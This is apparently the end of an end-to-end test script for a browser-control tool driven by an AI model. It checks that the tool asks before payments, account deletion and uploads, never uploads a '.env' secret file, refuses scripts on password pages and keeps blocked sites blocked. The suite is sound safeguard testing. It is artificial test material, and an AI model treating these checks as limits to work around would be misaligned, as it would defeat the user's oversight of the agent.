  check("Tab then Enter onto Pay now asks on Auto (the key that acts is checked where it lands)", asked.length === before16 + 1 && /^Press Enter .* in Pay now/.test(asked.at(-1).title) && /Asks even on Auto: this pays/.test(asked.at(-1).why ?? "") && (await titleOf(revTab)) === "Paid", JSON.stringify(asked.slice(before16)));
  await call(revUrl, "navigate", { url: `${base}/tabpay`, tabId: revTab });
  const tp2 = textOf(await call(revUrl, "read_page", { tabId: revTab }));
  await call(revUrl, "computer", { action: "left_click", ref: refIn(tp2, "link", "Continue"), tabId: revTab });
  asked = await askedOf("chat-review");
  check("a link to a checkout page asks on Auto", /Asks even on Auto: this goes to a payment page/.test(asked.at(-1).why ?? ""), JSON.stringify(asked.at(-1)));
  await call(revUrl, "navigate", { url: `${base}/tabpay`, tabId: revTab });
  const tp3 = textOf(await call(revUrl, "read_page", { tabId: revTab }));
  const n17 = (await askedOf("chat-review")).length;
  await call(revUrl, "form_input", { ref: refIn(tp3, "checkbox", "Delete my account"), value: true, tabId: revTab });
  asked = await askedOf("chat-review");
  check("form_input on a box labelled Delete my account asks on Auto", asked.length === n17 + 1 && /this deletes/.test(asked.at(-1).why ?? ""), JSON.stringify(asked.at(-1)));
  await call(revUrl, "computer", { action: "left_click", ref: refIn(tp3, "textbox", "Note"), tabId: revTab });
  await call(revUrl, "computer", { action: "key", text: "shift+1 shift+a", tabId: revTab });
  check("shift with a digit types its symbol", (await js(revTab, "document.getElementById('t').value")) === "!A", await js(revTab, "document.getElementById('t').value"));
  // The model's own keys never count as yours (what's yours isn't held to the model's rules): a
  // page it sends to a blocked site straight after is still stopped.
  await call(revUrl, "computer", { action: "key", text: "Tab", tabId: revTab });
  await app.evaluate(() => globalThis.testBrowserPrefs({ site: "https://blocked-after-keys.example", access: "block" }));
  await js(revTab, `location.href = "https://blocked-after-keys.example/"`).catch(() => {});
  const afterKeys = await call(revUrl, "computer", { action: "wait", duration: 1, tabId: revTab });
  check("…and a page sent to a blocked site straight after the model's keys is still stopped", /blocked-after-keys\.example.*blocked for models/.test(textOf(afterKeys)), textOf(afterKeys).slice(0, 300));
  await app.evaluate(() => globalThis.testBrowserPrefs({ site: "https://blocked-after-keys.example", access: null }));
  // A call waiting in the chat's queue goes by the mode when it runs.
  await call(revUrl, "navigate", { url: shop, tabId: revTab });
  const sr = await shopRefs(revUrl, revTab);
  await hold("chat-review");
  const heldPay = call(revUrl, "computer", { action: "left_click", ref: sr.pay, tabId: revTab });
  await pending("chat-review");
  const queued = call(revUrl, "computer", { action: "left_click", ref: sr.details, tabId: revTab });
  await setMode("chat-review", "default");
  const n18 = (await askedOf("chat-review")).length;
  await answer(true, "chat-review");
  await heldPay;
  await queued;
  asked = await askedOf("chat-review");
  check("a queued call asks when the chat switched from Auto to Ask first meanwhile", asked.length === n18 + 1 && /^Click Show details/.test(asked.at(-1).title), JSON.stringify(asked.slice(n18)));
  await setMode("chat-review", "auto");
  await prefs({ setting: "allowScripts", value: true });
  await call(revUrl, "navigate", { url: `${other}/hiddenpw`, tabId: revTab });
  const hiddenScript = await call(revUrl, "javascript_tool", { action: "javascript_exec", text: "1", tabId: revTab });
  check("scripts never run where a hidden password field holds something", hiddenScript?.isError === true && /holds something/.test(textOf(hiddenScript)), textOf(hiddenScript));
  await prefs({ setting: "allowScripts", value: false });
  for (const id of ["chat-askfirst", "chat-plan", "chat-auto", "chat-allowed", "chat-free", "chat-review"]) await app.evaluate(({}, i) => globalThis.testBrowserRelease(i), id);
  for (const t of (await state()).tabs.filter((t) => /Shop|Looked|Paid|Second/.test(t.title) && !t.agent)) await win.evaluate((id) => window.conversations.browser.close(id), t.id);

  // 17. Uploading files: asks in every mode (Auto too), never a secret
  const upUrl = await chat("claude-opus-5-5", "chat-upload", true);
  const upTab = await tabFor(upUrl);
  await call(upUrl, "navigate", { url: `${base}/upload`, tabId: upTab });
  const attach = refIn(textOf(await call(upUrl, "read_page", { tabId: upTab })), "label", /Attach files/);
  const upFile = path.join(os.tmpdir(), `upload-e2e-${Date.now()}.txt`);
  fs.writeFileSync(upFile, "hello upload");
  const uploaded = await call(upUrl, "file_upload", { paths: [upFile], ref: attach, tabId: upTab });
  const upAsked = await askedOf("chat-upload");
  check("a model can upload a file through the attach button", !uploaded?.isError && /Got upload-e2e-\d+\.txt 12/.test(textOf(uploaded)), textOf(uploaded));
  check("…and it asked first even on Auto, naming the file and the site", upAsked.some((a) => /^Upload upload-e2e-\d+\.txt \(1 KB\) to localhost/.test(a.title)), JSON.stringify(upAsked));
  const two = await call(upUrl, "file_upload", { paths: [upFile, upFile], ref: attach, tabId: upTab });
  check("two files into a field that takes one are refused", two?.isError === true && /takes one file/.test(textOf(two)), textOf(two));
  const envFile = path.join(os.tmpdir(), ".env");
  fs.writeFileSync(envFile, "SECRET=1");
  const secret = await call(upUrl, "file_upload", { paths: [envFile], ref: attach, tabId: upTab });
  check("a file named like a secret is never uploaded", secret?.isError === true && /never uploads/.test(textOf(secret)), textOf(secret));
  // After a script on the page (Auto: it doesn't ask), files go only into a page loaded afresh.
  await prefs({ setting: "allowScripts", value: true });
  await call(upUrl, "navigate", { url: `${other}/upload`, tabId: upTab });
  const attachOther = refIn(textOf(await call(upUrl, "read_page", { tabId: upTab })), "label", /Attach files/);
  const leftSet = await call(upUrl, "javascript_tool", { action: "javascript_exec", text: "window.__left = 1", tabId: upTab });
  check("…a script runs on the upload page on Auto", !leftSet?.isError, textOf(leftSet));
  const afterScriptUp = await call(upUrl, "file_upload", { paths: [upFile], ref: attachOther, tabId: upTab });
  check("after a script, an upload reloads the page first and asks the model to read it again", afterScriptUp?.isError === true && /loaded it afresh before handing it your files/.test(textOf(afterScriptUp)), textOf(afterScriptUp));
  const attachNew = refIn(textOf(await call(upUrl, "read_page", { tabId: upTab })), "label", /Attach files/);
  const upAgain = await call(upUrl, "file_upload", { paths: [upFile], ref: attachNew, tabId: upTab });
  check("…and once the page is new, the upload goes ahead", !upAgain?.isError && /Got upload-e2e-\d+\.txt 12/.test(textOf(upAgain)), textOf(upAgain));
  const leftGone = await call(upUrl, "javascript_tool", { action: "javascript_exec", text: "String(window.__left)", tabId: upTab });
  check("…and nothing the script left was there", textOf(leftGone).trim() === "undefined", textOf(leftGone));
  await prefs({ setting: "allowScripts", value: false });
  fs.rmSync(upFile, { force: true });
  fs.rmSync(envFile, { force: true });
  await app.evaluate(({}, i) => globalThis.testBrowserRelease(i), "chat-upload");

  // 18. The computer tool's actions, form_input, find, read_page's options, get_page_text and history
  const ptUrl = await chat("claude-opus-5-5", "chat-points", true);
  const ptTab = await tabFor(ptUrl);
  const act = (args) => call(ptUrl, "computer", { ...args, tabId: ptTab });
  await call(ptUrl, "navigate", { url: `${other}/big`, tabId: ptTab });
  const beforeShot = await act({ action: "left_click", coordinate: [20, 20] });
  check("clicking at a position needs a screenshot of the page first", beforeShot?.isError === true && /screenshot/.test(textOf(beforeShot)), textOf(beforeShot));
  const bigShot = await act({ action: "screenshot" });
  const [fw, fh] = (/coordinate frame is (\d+)x(\d+)/.exec(textOf(bigShot)) ?? []).slice(1).map(Number);
  const outside = await act({ action: "left_click", coordinate: [fw + 500, 20] });
  check("a position outside the screenshot's frame is refused", outside?.isError === true && /outside the coordinate frame/.test(textOf(outside)), textOf(outside));
  const at = await act({ action: "left_click", coordinate: [20, 20] });
  check("a click at a position clicks what's there", !at?.isError && /Big clicked/.test(textOf(at)), textOf(at));
  // A drag (the range's thumb, from its left end to most of the way along), positions in the frame.
  const [cssW, cssH] = await js(ptTab, "[innerWidth, innerHeight]");
  const k = fw / cssW;
  await act({ action: "screenshot" });
  const dragged = await act({ action: "left_click_drag", start_coordinate: [Math.round(18 * k), Math.round((cssH - 28) * k)], coordinate: [Math.round(280 * k), Math.round((cssH - 28) * k)] });
  const range = Number(await js(ptTab, `document.getElementById("r").value`));
  check("left_click_drag drags (a range's thumb moves along)", !dragged?.isError && range > 50, `${range} ${textOf(dragged).slice(0, 100)}`);
  const zoomed = await act({ action: "zoom", region: [0, 0, 100, 50] });
  const zoomPng = zoomed?.content?.[0]?.data ? Buffer.from(zoomed.content[0].data, "base64") : null;
  check("zoom returns the region enlarged", !!zoomPng && zoomPng.readUInt32BE(16) > 100 && Math.abs(zoomPng.readUInt32BE(16) / zoomPng.readUInt32BE(20) - 2) < 0.1, zoomPng ? `${zoomPng.readUInt32BE(16)}x${zoomPng.readUInt32BE(20)}` : textOf(zoomed));
  const zoomScaled = await act({ action: "zoom", region: [0, 0, 100, 50], scale: 0.5 });
  check("…and smaller with a scale", Buffer.from(zoomScaled.content[0].data, "base64").readUInt32BE(16) < zoomPng.readUInt32BE(16));
  await call(ptUrl, "navigate", { url: `${other}/files`, tabId: ptTab });
  const ft2 = textOf(await call(ptUrl, "read_page", { tabId: ptTab }));
  const fileRef = refIn(ft2, "option", "Conversations app");
  const once = await act({ action: "left_click", ref: fileRef });
  const twice = await act({ action: "double_click", ref: fileRef });
  check("a click selects a file; a double-click opens it", /Selected/.test(textOf(once)) && /Opened file/.test(textOf(twice)), `${textOf(once).slice(0, 60)} / ${textOf(twice).slice(0, 60)}`);
  const tripled = await act({ action: "triple_click", ref: refIn(ft2, "paragraph", "Three little words") });
  check("triple_click is a triple click (it selects the paragraph)", /Tripled Three little words/.test(textOf(tripled)), textOf(tripled).slice(0, 80));
  const context = await act({ action: "right_click", ref: refIn(ft2, "generic", "Right here") });
  check("right_click opens the page's context menu", /Context menu/.test(textOf(context)), textOf(context).slice(0, 80));
  const plainClick = await act({ action: "left_click", ref: refIn(ft2, "button", "Modified") });
  const shiftClick = await act({ action: "left_click", ref: refIn(ft2, "button", "Modified"), modifiers: "shift" });
  check("a click with modifiers holds them", /Plain click/.test(textOf(plainClick)) && /Shift click/.test(textOf(shiftClick)), textOf(shiftClick).slice(0, 80));
  const hovered = await act({ action: "hover", ref: refIn(ft2, "generic", "Hover me") });
  check("hover moves the pointer over it", /Hovered/.test(textOf(hovered)), textOf(hovered).slice(0, 80));
  const boxed = await call(ptUrl, "form_input", { ref: refIn(ft2, "checkbox", "Remember"), value: true, tabId: ptTab });
  check("form_input ticks a checkbox", !boxed?.isError && /Checkbox checked/.test(textOf(boxed)) && (await titleOf(ptTab)) === "Remember true", textOf(boxed));
  const notBool = await call(ptUrl, "form_input", { ref: refIn(ft2, "checkbox", "Remember"), value: "yes", tabId: ptTab });
  check("…and wants true or false for one", notBool?.isError === true && /boolean/.test(textOf(notBool)), textOf(notBool));
  const byText = await call(ptUrl, "form_input", { ref: refIn(ft2, "combobox", "Fruit"), value: "Banana", tabId: ptTab });
  const byValue = await call(ptUrl, "form_input", { ref: refIn(ft2, "combobox", "Fruit"), value: "a", tabId: ptTab });
  check("form_input picks a select's option by its text or value", /Selected option "Banana"/.test(JSON.parse(textOf(byText)).done) && /Selected option "a"/.test(JSON.parse(textOf(byValue)).done) && (await titleOf(ptTab)) === "Fruit a", `${textOf(byText).slice(0, 80)} / ${textOf(byValue).slice(0, 80)}`);
  const missing = await call(ptUrl, "form_input", { ref: refIn(ft2, "combobox", "Fruit"), value: "Cherry", tabId: ptTab });
  check("…and lists the options when there's none such", missing?.isError === true && /Available options: "Apple"/.test(textOf(missing)), textOf(missing));
  const found = textOf(await call(ptUrl, "find", { query: "pay now button", tabId: ptTab }));
  check("find lists matching elements with their refs", /^Page: /.test(found) && /Found \d+ matching element/.test(found) && new RegExp(`- ${refIn(ft2, "button", "Pay now")}: button "Pay now"`).test(found), found.slice(0, 300));
  const nothing = await call(ptUrl, "find", { query: "zebra crossing", tabId: ptTab });
  check("…and says when nothing matches", nothing?.isError === true && /No matching elements found/.test(textOf(nothing)), textOf(nothing));
  const interactive = textOf(await call(ptUrl, "read_page", { tabId: ptTab, filter: "interactive" }));
  check("read_page with filter interactive lists only what you act on", /button "Pay now"/.test(interactive) && !/Right here/.test(interactive) && !/\n {2,}\S/.test(interactive), interactive.slice(0, 300));
  const formRef = refIn(ft2, "form", "");
  const part = textOf(await call(ptUrl, "read_page", { tabId: ptTab, ref_id: formRef }));
  check("read_page with ref_id reads only that part", /button "Pay now"/.test(part) && !/Conversations app/.test(part), part.slice(0, 300));
  const shallow = textOf(await call(ptUrl, "read_page", { tabId: ptTab, ref_id: formRef, depth: 0 }));
  check("…and depth limits how deep it goes", /form/.test(shallow) && !/Pay now/.test(shallow), shallow.slice(0, 200));
  const cut = textOf(await call(ptUrl, "read_page", { tabId: ptTab, max_chars: 120 }));
  check("…and a long page is cut at a line with Chrome's note", /\[output truncated at 120 of \d+ characters\. Pass a larger max_chars \(default 50000\)/.test(cut), cut.slice(-200));
  const stale = await call(ptUrl, "read_page", { tabId: ptTab, ref_id: "ref_99999" });
  check("…an unknown ref_id says to read again", stale?.isError === true && /No element found with reference/.test(textOf(stale)), textOf(stale));
  const bottom = refIn(ft2, "button", "At the bottom");
  const scrolledTo = await act({ action: "scroll_to", ref: bottom });
  check("scroll_to brings an element into view", !scrolledTo?.isError && (await js(ptTab, "scrollY")) > 1000, textOf(scrolledTo).slice(0, 100));
  await js(ptTab, "scrollTo(0, 0)");
  await act({ action: "screenshot" });
  const scrolled = await act({ action: "scroll", coordinate: [100, 100], scroll_direction: "down", scroll_amount: 3 });
  check("scroll scrolls by wheel ticks", /Scrolled down by 3 ticks/.test(textOf(scrolled)) && (await js(ptTab, "scrollY")) === 300, `${textOf(scrolled).slice(0, 120)} ${await js(ptTab, "scrollY")}`);
  const waited = Date.now();
  await act({ action: "wait", duration: 0.5 });
  check("wait waits", Date.now() - waited >= 450);
  check("…at most 10 seconds", (await act({ action: "wait", duration: 11 }))?.isError === true);
  await call(ptUrl, "navigate", { url: `${other}/article`, tabId: ptTab });
  const article = textOf(await call(ptUrl, "get_page_text", { tabId: ptTab }));
  check("get_page_text reads the main part first", /^Title: Article/.test(article) && /Source element: <main>/.test(article) && /A gulet is a wooden/.test(article) && !/Menu Home/.test(article), article.slice(0, 200));
  const shortText = textOf(await call(ptUrl, "get_page_text", { tabId: ptTab, max_chars: 100 }));
  check("…and is cut with Chrome's note when asked for less", /\[output truncated at 100 of \d+ characters\. Pass a larger max_chars \(default 50000\) to see more, or use read_page with a ref_id to focus on a smaller section\.\]/.test(shortText), shortText.slice(-200));
  const wentBack = await call(ptUrl, "navigate", { url: "back", tabId: ptTab });
  check("navigate back goes back", /\/files"/.test(textOf(wentBack)), textOf(wentBack));
  const wentForward = await call(ptUrl, "navigate", { url: "forward", tabId: ptTab });
  check("navigate forward goes forward", /\/article"/.test(textOf(wentForward)), textOf(wentForward));
  await call(ptUrl, "navigate", { url: `${other}/canvas`, tabId: ptTab });
  await act({ action: "screenshot" });
  const canvasTwice = await act({ action: "double_click", coordinate: [20, 20] });
  check("a double-click at a position reaches a canvas as one", /Canvas double/.test(textOf(canvasTwice)), textOf(canvasTwice).slice(0, 60));
  check("…and the model carries on in the tab after its own presses and keys", !(await call(ptUrl, "read_page", { tabId: ptTab }))?.isError);

  // Scripts: off unless turned on; then asked for with the code, except on Auto or with no restrictions.
  await call(ptUrl, "navigate", { url: `${other}/big`, tabId: ptTab });
  const offScript = await call(ptUrl, "javascript_tool", { action: "javascript_exec", text: "document.title", tabId: ptTab });
  check("scripts are refused while they're off", offScript?.isError === true && /off in this workspace/.test(textOf(offScript)), textOf(offScript));
  await prefs({ setting: "allowScripts", value: true });
  await setMode("chat-points", "default");
  const askedScripts = (await askedOf("chat-points")).length;
  const ran = await call(ptUrl, "javascript_tool", { action: "javascript_exec", text: "const a = 2;\na + 3", tabId: ptTab });
  const asked18 = await askedOf("chat-points");
  check("with scripts on, one runs after asking and showing the code, its last expression returned", !ran?.isError && textOf(ran).trim() === "5" && asked18.length === askedScripts + 1 && /^Run a script on/.test(asked18.at(-1).title), textOf(ran));
  const awaited = await call(ptUrl, "javascript_tool", { action: "javascript_exec", text: "await new Promise((r) => setTimeout(() => r({ ok: 7 }), 50))", tabId: ptTab });
  check("…top-level await works", /"ok": 7/.test(textOf(awaited)), textOf(awaited));
  const thrown = await call(ptUrl, "javascript_tool", { action: "javascript_exec", text: "throw new Error('nope')", tabId: ptTab });
  check("…and an error comes back as one", thrown?.isError === true && /JavaScript execution error: .*nope/.test(textOf(thrown)), textOf(thrown));
  const askedChange = (await askedOf("chat-points")).length;
  await call(ptUrl, "javascript_tool", { action: "javascript_exec", text: "document.title = 'Changed by a script'", tabId: ptTab });
  await win.waitForTimeout(1000);
  const afterScript = textOf(await call(ptUrl, "read_page", { tabId: ptTab }));
  check("…and what a script changes stays (no reload, as in Claude in Chrome)", afterScript.startsWith("Page: Changed by a script\n") && (await askedOf("chat-points")).length === askedChange + 1, afterScript.slice(0, 60));
  await setMode("chat-points", "auto");
  const beforeAuto = (await askedOf("chat-points")).length;
  const onAuto = await call(ptUrl, "javascript_tool", { action: "javascript_exec", text: "2 * 4", tabId: ptTab });
  check("…on Auto a script runs without asking", textOf(onAuto).trim() === "8" && (await askedOf("chat-points")).length === beforeAuto, textOf(onAuto));
  // Back to a page a script ran in brings a new document, never the old one kept alive (no back/forward cache).
  await call(ptUrl, "javascript_tool", { action: "javascript_exec", text: "window.__kept = 1", tabId: ptTab });
  await call(ptUrl, "navigate", { url: `${other}/article`, tabId: ptTab });
  await call(ptUrl, "navigate", { url: "back", tabId: ptTab });
  const kept = await call(ptUrl, "javascript_tool", { action: "javascript_exec", text: "String(window.__kept)", tabId: ptTab });
  check("…and going back to a scripted page loads it afresh", textOf(kept).trim() === "undefined", textOf(kept));
  await setMode("chat-points", "default");
  await prefs({ setting: "noRestrictions", value: true });
  const before = (await askedOf("chat-points")).length;
  const free = await call(ptUrl, "javascript_tool", { action: "javascript_exec", text: "1 + 1", tabId: ptTab });
  check("…with no restrictions a script runs without asking", textOf(free).trim() === "2" && (await askedOf("chat-points")).length === before, textOf(free));
  await prefs({ setting: "noRestrictions", value: false });
  await setMode("chat-points", "auto");
  await call(ptUrl, "navigate", { url: `${other}/form`, tabId: ptTab });
  const pwScript = await call(ptUrl, "javascript_tool", { action: "javascript_exec", text: "1", tabId: ptTab });
  check("…but never on a page with a password field", pwScript?.isError === true && /sign-in or payment field/.test(textOf(pwScript)), textOf(pwScript));
  await prefs({ setting: "allowScripts", value: false });
  await app.evaluate(({}, i) => globalThis.testBrowserRelease(i), "chat-points");

  // 15. The most tabs: a model is told, nothing breaks
  await app.evaluate(() => globalThis.testBrowserScope("chat-fourth"));
  for (let i = (await state()).tabs.length; i < 12; i++) await win.evaluate((u) => window.conversations.browser.open(u), `${base}/two?${i}`);
  const fourthUrl = await chat("claude-opus-5-5", "chat-fourth", false);
  const full = await call(fourthUrl, "tabs_context_mcp", { createIfEmpty: true });
  check("with 12 tabs open, a model is told to ask you to close some", full?.isError === true && /12 tabs/.test(textOf(full)), textOf(full));
  check("…and the first chat still works", !(await call(claudeUrl, "read_page", { tabId: t1wc }))?.isError);

  for (const t of (await state()).tabs) await win.evaluate((id) => window.conversations.browser.close(id), t.id);
} catch (e) {
  check("no unexpected error", false, `${e.stack} cause: ${e.cause?.stack ?? e.cause}`);
} finally {
  await app.close();
  server.close();
  shopServer.close();
}
console.log(failed ? `\n${failed} failed` : "\nall passed");
process.exit(failed ? 1 : 0);
